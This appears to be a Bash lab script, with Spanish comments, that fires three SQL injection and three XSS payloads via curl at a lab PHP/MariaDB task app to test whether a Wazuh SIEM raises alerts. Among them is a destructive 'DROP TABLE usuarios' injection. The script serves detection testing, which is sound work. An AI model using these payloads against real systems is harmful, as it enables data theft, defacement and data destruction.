#!/bin/bash
# Reproduce los 6 payloads de prueba (SQLi-01..03, XSS-01..03) documentados en
# diseno/plan_pruebas/plan_pruebas.md contra la aplicacion real de
# CLIENTE2-LINUX-WEB (lista de tareas en PHP + MariaDB). Ejecutar desde
# ATACANTE-POC (o cualquier host con acceso a la red del laboratorio).
#
# Uso: ./ataques_sqli_xss.sh [IP_CLIENTE2-LINUX-WEB]
# Por defecto usa 172.30.105.152 (IP del laboratorio original).

set -u
TARGET="${1:-172.30.105.152}"
BASE="http://${TARGET}"

pausa() { echo; read -p "Enter para continuar con el siguiente payload... " _; }

echo "=== Objetivo: ${BASE} ==="
echo "Antes de empezar, confirma que el agente Wazuh esta activo en CLIENTE2-LINUX-WEB"
echo "y que puedes ver el dashboard (https://<IP_SIEM-WAZUH-POC>) desde este equipo."
pausa

echo ">>> SQLi-01 | id=1' OR '1'='1  (no deberia generar alerta con el ruleset por defecto)"
curl -s -G "${BASE}/" --data-urlencode "id=1' OR '1'='1" -o /dev/null -w "HTTP %{http_code}\n"
pausa

echo ">>> SQLi-02 | search=1' UNION SELECT NULL,NULL-- -  (deberia generar alerta: regla 31106)"
curl -s -G "${BASE}/" --data-urlencode "search=1' UNION SELECT NULL,NULL-- -" -o /dev/null -w "HTTP %{http_code}\n"
pausa

echo ">>> SQLi-03 | id=1; DROP TABLE usuarios--  (nunca contra datos reales; no deberia generar alerta)"
curl -s -G "${BASE}/" --data-urlencode "id=1; DROP TABLE usuarios--" -o /dev/null -w "HTTP %{http_code}\n"
pausa

echo ">>> XSS-01 | comentario=<script>alert(1)</script>  (deberia generar alerta: regla 31106)"
curl -s -G "${BASE}/" --data-urlencode "comentario=<script>alert(1)</script>" -o /dev/null -w "HTTP %{http_code}\n"
pausa

echo ">>> XSS-02 | titulo=<img src=x onerror=alert(1)> (POST real al formulario de tareas;"
echo "    ajustar el nombre del campo/accion si tu index.php usa otros distintos a 'titulo')"
curl -s -X POST "${BASE}/" --data-urlencode "titulo=<img src=x onerror=alert(1)>" -o /dev/null -w "HTTP %{http_code}\n"
pausa

echo ">>> XSS-03 | q=\"><svg onload=alert(1)>  (no deberia generar alerta con el ruleset por defecto)"
curl -s -G "${BASE}/" --data-urlencode 'q="><svg onload=alert(1)>' -o /dev/null -w "HTTP %{http_code}\n"

echo
echo "=== Listo. Verifica los resultados en el dashboard (modulo Threat Hunting / Events) ==="
echo "    o consultando el indice wazuh-alerts-* filtrado por el agente cliente2-linux-web."
